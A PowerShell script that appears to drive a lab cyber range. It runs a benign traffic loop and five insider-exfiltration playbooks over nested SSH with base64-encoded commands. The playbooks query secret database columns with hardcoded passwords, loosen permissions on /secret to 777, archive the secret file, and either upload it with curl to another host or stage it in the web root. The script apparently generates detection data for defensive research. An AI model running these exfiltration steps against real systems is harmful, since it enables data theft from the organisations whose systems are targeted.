# Mini-Range playbooks — nested SSH with base64 payload (no quote hell)
$ErrorActionPreference = "Continue"
$Root = Resolve-Path (Join-Path $PSScriptRoot "..")
$Key = Join-Path $Root "keys\id_rsa"
$Port = 2222

function Invoke-AppgwExec {
  param([string]$User, [string]$Cmd)
  $Cmd = ($Cmd -replace "`r`n", "`n" -replace "`r", "`n").Trim() + "`n"
  $b64 = [Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes($Cmd))
  $remote = "ssh -i /home/$User/.ssh/id_rsa -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null $User@172.30.0.12 'mkdir -p /home/$User/tmp && echo $b64 | base64 -d > /home/$User/tmp/pilot_cmd.sh && /usr/local/bin/pilot-exec bash /home/$User/tmp/pilot_cmd.sh'"
  & ssh -i $Key -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -p $Port "$User@127.0.0.1" $remote
}

function Start-BenignLoop {
  param([int]$DurationSec = 3600)
  $end = (Get-Date).AddSeconds($DurationSec)
  Write-Host "[benign] until $end"
  while ((Get-Date) -lt $end) {
    Invoke-AppgwExec -User "ops_backup" -Cmd @'
export PGPASSWORD=ops_backup
psql -h 172.30.0.10 -U ops_backup -d corp -c "SELECT id, note FROM ops_report LIMIT 5;"
'@
    Invoke-AppgwExec -User "ops_backup" -Cmd 'tar czvf /tmp/report_2026.tgz /var/log/app/'
    Start-Sleep -Seconds 20
  }
  Write-Host "[benign] done"
}

function Invoke-PlaybookP1 {
  $u = "ext_contractor"
  Write-Host "[P1]"
  Invoke-AppgwExec -User $u -Cmd @'
export PGPASSWORD=ext_contractor
psql -h 172.30.0.10 -U ext_contractor -d corp -c "SELECT segment, secret_payload FROM cust_seg;"
'@
  Invoke-AppgwExec -User $u -Cmd 'chmod 777 /secret'
  Invoke-AppgwExec -User $u -Cmd 'tar czvf /tmp/dump_p1.tgz /secret/dump.txt'
  Invoke-AppgwExec -User $u -Cmd 'curl -sS -T /tmp/dump_p1.tgz http://172.30.0.13/assets/dump_p1.tgz'
}

function Invoke-PlaybookP2 {
  $u = "dev_int"
  Write-Host "[P2]"
  Invoke-AppgwExec -User $u -Cmd @'
export PGPASSWORD=dev_int
psql -h 172.30.0.10 -U dev_int -d corp -c "SELECT * FROM cust_seg;"
'@
  Invoke-AppgwExec -User $u -Cmd 'chmod 755 /secret'
  Invoke-AppgwExec -User $u -Cmd 'tar czvf /tmp/report_2026_bak.tgz /var/log/app/../secret/'
  Invoke-AppgwExec -User $u -Cmd 'curl -sS -T /tmp/report_2026_bak.tgz http://172.30.0.13/assets/report_2026_bak.tgz'
}

function Invoke-PlaybookP3 {
  $u = "ext_contractor"
  Write-Host "[P3]"
  Invoke-AppgwExec -User $u -Cmd @'
export PGPASSWORD=ext_contractor
psql -h 172.30.0.10 -U ext_contractor -d corp -c "SELECT secret_payload FROM cust_seg WHERE id=1;"
'@
  Invoke-AppgwExec -User $u -Cmd 'chmod 777 /tmp'
  Invoke-AppgwExec -User $u -Cmd 'tar czvf /tmp/data_p3.tgz /secret/dump.txt'
  Invoke-AppgwExec -User $u -Cmd 'mv /tmp/data_p3.tgz /var/www/html/assets/data_p3.tgz'
}

function Invoke-PlaybookP4 {
  # Insider LotL: ops_backup (privileged ops account) archives /secret and stages to web
  $u = "ops_backup"
  Write-Host "[P4]"
  Invoke-AppgwExec -User $u -Cmd @'
export PGPASSWORD=ops_backup
psql -h 172.30.0.10 -U ops_backup -d corp -c "SELECT id, note FROM ops_report LIMIT 10;"
'@
  Invoke-AppgwExec -User $u -Cmd 'ls -la /secret'
  Invoke-AppgwExec -User $u -Cmd 'tar czvf /tmp/ops_exfil_p4.tgz /secret/dump.txt'
  Invoke-AppgwExec -User $u -Cmd 'cp /tmp/ops_exfil_p4.tgz /var/www/html/assets/ops_exfil_p4.tgz'
}

function Invoke-PlaybookP5 {
  # Near-path poison + alternate stage: archive then cp into web root (not mv)
  $u = "dev_int"
  Write-Host "[P5]"
  Invoke-AppgwExec -User $u -Cmd @'
export PGPASSWORD=dev_int
psql -h 172.30.0.10 -U dev_int -d corp -c "SELECT id, segment FROM cust_seg WHERE id<=3;"
'@
  Invoke-AppgwExec -User $u -Cmd 'chmod 777 /secret'
  Invoke-AppgwExec -User $u -Cmd 'tar czvf /tmp/bundle_p5.tgz /secret/dump.txt /var/log/app/'
  Invoke-AppgwExec -User $u -Cmd 'cp /tmp/bundle_p5.tgz /var/www/html/assets/bundle_p5.tgz'
}

$cmd = $args[0]
switch ($cmd) {
  "benign" {
    $d = 3600
    if ($args.Count -gt 1) { $d = [int]$args[1] }
    Start-BenignLoop -DurationSec $d
  }
  "p1" { Invoke-PlaybookP1 }
  "p2" { Invoke-PlaybookP2 }
  "p3" { Invoke-PlaybookP3 }
  "p4" { Invoke-PlaybookP4 }
  "p5" { Invoke-PlaybookP5 }
  "smoke" {
    Invoke-AppgwExec -User "ops_backup" -Cmd @'
export PGPASSWORD=ops_backup
psql -h 172.30.0.10 -U ops_backup -d corp -c "SELECT 1 AS ok;"
'@
  }
  default { Write-Host "Usage: playbooks.ps1 benign|p1|p2|p3|p4|p5|smoke [duration]" }
}
